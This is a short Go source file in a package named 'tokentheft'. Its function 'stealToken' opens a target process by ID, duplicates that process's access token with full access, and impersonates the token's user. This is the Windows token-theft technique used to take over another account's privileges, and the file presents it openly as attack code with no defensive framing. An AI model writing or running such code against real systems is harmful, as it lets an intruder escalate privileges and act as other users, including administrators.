package tokentheft

import "golang.org/x/sys/windows"

func stealToken(pid uint32) (windows.Token, error) {
	var tok, dup windows.Token
	h, err := windows.OpenProcess(windows.PROCESS_QUERY_INFORMATION, false, pid)
	if err != nil {
		return 0, err
	}
	if err := windows.OpenProcessToken(h, windows.TOKEN_DUPLICATE|windows.TOKEN_QUERY, &tok); err != nil {
		return 0, err
	}
	if err := windows.DuplicateTokenEx(tok, windows.TOKEN_ALL_ACCESS, nil, windows.SecurityImpersonation, windows.TokenPrimary, &dup); err != nil {
		return 0, err
	}
	return dup, ImpersonateLoggedOnUser(dup)
}
